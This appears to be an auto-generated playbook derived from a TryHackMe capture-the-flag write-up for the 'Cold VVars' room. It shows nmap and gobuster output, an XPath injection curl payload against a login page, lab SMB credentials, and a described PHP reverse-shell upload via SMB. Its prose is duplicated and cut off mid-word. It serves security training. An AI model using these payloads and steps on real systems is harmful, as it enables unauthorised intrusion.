# Cold VVars

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2C6617BADD36EC73`
> Repository: munazzir/Tryhackme-Writeup
> Original path: Cold_VVars.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Cold_VVars.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

COLDVVARS ========= Initial scan with nmap smb shared are not allowed anonymous login so we need to find some credentials. there are 2 webpage are hosted in 2 ports try gobuster and find any hidden directory found note.txt file in port 8080. next gobuster scan 2nd website on port 8081. we can find login page in there, after trying something figure it out its vulnerable to XPath Injection you can read about it here. using this command now lets try those username and password with smb, luckily one set match. login in smb using smbclient and download any interesting file. smbclient //{target_ip}/SECURED --user=ArthurMorgan%DeadEye when we download we can see its content same as note.txt we found in web. so we can upload php reverse shell to same smb share start nc listner and execute file and get the shell. There are so many tmux sessions maybe those will come in handy. currently we are ww

## Concept

COLDVVARS ========= Initial scan with nmap smb shared are not allowed anonymous login so we need to find some credentials. there are 2 webpage are hosted in 2 ports try gobuster and find any hidden directory found note.txt file in port 8080. next gobuster scan 2nd website on port 8081. we can find login page in there, after trying something figure it out its vulnerable to XPath Injection you can read about it here. using this command now lets try those username and password with smb, luckily one set match. login in smb using smbclient and download any interesting file. smbclient //{target_ip}/SECURED --user=ArthurMorgan%DeadEye when we download we can see its content same as note.txt we found in web. so we can upload php reverse shell to same smb share start nc listner and execute file and get the shell. There are so many tmux sessions maybe those will come in handy. currently we are ww

## Objective

Reproduce the documented solution for Cold VVars and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, gobuster, dirb, curl, netcat, file, smbclient

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Nmap 7.91 scan initiated Mon Jul 12 18:35:15 2021 as: nmap --min-rate 300 -sC -sV -A -oN initial {target_ip}
Nmap scan report for {target_ip} ({target_ip})
Host is up (0.14s latency).
Not shown: 996 closed ports
PORT     STATE SERVICE     VERSION
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 4.7.6-Ubuntu (workgroup: WORKGROUP)
8080/tcp open  http        Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
8082/tcp open  http        Node.js Express framework
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
Service Info: Host: INCOGNITO

Host script results:
|_clock-skew: mean: 1m35s, deviation: 0s, median: 1m35s
|_nbstat: NetBIOS name: INCOGNITO, NetBIOS user: , NetBIOS MAC:  (unknown)
| smb-os-discovery:
|   OS: Windows 6.1 (Samba 4.7.6-Ubuntu)
|   Computer name: incognito
|   NetBIOS computer name: INCOGNITO\x00
|   Domain name: \x00
|   FQDN: incognito
|_  System time: 2021-07-12T13:07:07+00:00
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-security-mode:
|   2.02:
|_    Message signing enabled but not required
| smb2-time:
|   date: 2021-07-12T13:07:07
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Jul 12 18:35:35 2021 -- 1 IP address (1 host up) scanned in 20.30 seconds
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** [+] Guest session       IP: {target_ip}:445    Name: {target_ip}                                      
        Disk            Permissions     Comment
        ----            -----------     -------
        print$          NO ACCESS       Printer Drivers
        SECURED         NO ACCESS       Dev
        IPC$            NO ACCESS       IPC Service (incognito server (Samba, Ubuntu))

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** └─$ gobuster dir -u http://{target_ip}:8080/dev  -w /usr/share/dirb/wordlists/common.txt -x txt,bak,old,html -t 40              1 ⚙
===============================================================
Gobuster v3.1.0
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}:8080/dev
[+] Method:                  GET
[+] Threads:                 40
[+] Wordlist:                /usr/share/dirb/wordlists/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.1.0
[+] Extensions:              txt,bak,old,html
[+] Timeout:                 10s
===============================================================
2021/07/13 21:33:43 Starting gobuster in directory enumeration mode
===============================================================
/.htpasswd            (Status: 403) [Size: 279]
/.htaccess            (Status: 403) [Size: 279]
/note.txt             (Status: 200) [Size: 45] 
===============================================================
2021/07/13 21:35:12 Finished
===============================================================

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** └─$ gobuster dir -u http://{target_ip}:8082  -w /usr/share/dirb/wordlists/common.txt -x txt,bak,old,html -t 40                  1 ⚙
===============================================================
Gobuster v3.1.0
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}:8082
[+] Method:                  GET
[+] Threads:                 40
[+] Wordlist:                /usr/share/dirb/wordlists/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.1.0
[+] Extensions:              bak,old,html,txt
[+] Timeout:                 10s
===============================================================
2021/07/13 21:39:51 Starting gobuster in directory enumeration mode
===============================================================
/Login                (Status: 200) [Size: 1605]
/login                (Status: 200) [Size: 1605]
/static               (Status: 301) [Size: 179] [--> /static/]
                                                              
===============================================================
2021/07/13 21:41:19 Finished
=======

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl -X 'POST' -d $'username=\" or 1=1 or \"a\"=\"a&password=<REDACTED_SECRET>' 'http://{target_ip}:8082/login'
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** └─$ smbmap -H {target_ip} -u ArthurMorgan -p DeadEye                      1 ⚙
[+] IP: {target_ip}:445        Name: {target_ip}                                
        Disk                    Permissions     Comment
        ----                    -----------     -------
        print$                  READ ONLY       Printer Drivers
        SECURED                 READ, WRITE     Dev
        IPC$                    NO ACCESS       IPC Service (incognito server (Samba, Ubuntu))

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `Cold_VVars.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Cold_VVars.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
